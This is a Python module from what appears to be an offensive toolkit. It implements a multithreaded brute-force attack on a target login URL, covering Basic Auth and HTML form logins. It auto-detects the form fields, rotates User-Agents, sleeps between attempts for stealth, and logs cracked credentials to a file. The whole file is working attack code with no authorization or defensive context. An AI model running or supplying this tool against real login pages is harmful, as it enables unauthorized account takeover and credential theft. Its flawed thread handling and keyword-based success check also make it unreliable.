# modules/brute_forcer.py

import requests
import threading
import re
import random
import time
from queue import Queue
from bs4 import BeautifulSoup

# Some random User-Agents
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) Gecko/20100101 Firefox/115.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Safari/605.1.15",
]

def run_brute_forcer():
    print("\n\033[93m[+] Starting Smart Brute Forcer...\033[0m")

    target = input("Enter target login URL: ").strip()
    attack_type = input("Attack type (1 = Basic Auth, 2 = Form Login): ").strip()

    # Load username wordlist
    user_file = input("Enter username wordlist path: ").strip()
    try:
        with open(user_file, "r") as f:
            usernames = [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print("\033[91m[ERROR] Username wordlist not found!\033[0m")
        return

    # Load password wordlist
    pass_file = input("Enter password wordlist path: ").strip()
    try:
        with open(pass_file, "r") as f:
            passwords = [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print("\033[91m[ERROR] Password wordlist not found!\033[0m")
        return

    # Auto-detect form fields if type = 2
    login_fields = {"username": "username", "password": "password"}
    if attack_type == "2":
        try:
            response = requests.get(target, headers={"User-Agent": random.choice(USER_AGENTS)}, timeout=5)
            soup = BeautifulSoup(response.text, "html.parser")
            inputs = soup.find_all("input")
            for inp in inputs:
                name = inp.get("name", "").lower()
                if "user" in name or "email" in name:
                    login_fields["username"] = inp.get("name")
                elif "pass" in name:
                    login_fields["password"] = inp.get("name")
        except Exception:
            print("\033[91m[!] Failed to auto-detect fields. Using default.\033[0m")

    q = Queue()
    for user in usernames:
        for pwd in passwords:
            q.put((user, pwd))

    found = {"status": False}

    def worker():
        while not q.empty() and not found["status"]:
            username, password = q.get()
            try:
                headers = {"User-Agent": random.choice(USER_AGENTS)}
                session = requests.Session()

                if attack_type == "1":  # Basic Auth
                    response = session.get(target, auth=(username, password), headers=headers, timeout=5)
                    if response.status_code == 200:
                        save_creds(username, password)
                        found["status"] = True
                        return

                elif attack_type == "2":  # Form-based login
                    data = {
                        login_fields["username"]: username,
                        login_fields["password"]: password
                    }
                    response = session.post(target, data=data, headers=headers, timeout=5)

                    if "Logout" in response.text or "dashboard" in response.text.lower():
                        save_creds(username, password)
                        found["status"] = True
                        return

                print(f"\033[90m[TRY] {username}:{password}\033[0m")

                # optional delay for stealth
                time.sleep(0.5)

            except requests.RequestException:
                pass
            q.task_done()

    def save_creds(user, pwd):
        print(f"\033[92m[FOUND] {user}:{pwd}\033[0m")
        with open("found_creds.txt", "a") as f:
            f.write(f"{target} -> {user}:{pwd}\n")
        print("\033[93m[+] Saved to found_creds.txt\033[0m")

    # Launch threads
    threads = []
    thread_count = 10
    for _ in range(thread_count):
        t = threading.Thread(target=worker)
        t.daemon = True
        t.start()
        threads.append(t)

    q.join()

    if not found["status"]:
        print("\n\033[91m[-] No valid credentials found.\033[0m")
    else:
        print("\n\033[93m[+] Brute forcing complete!\033[0m")
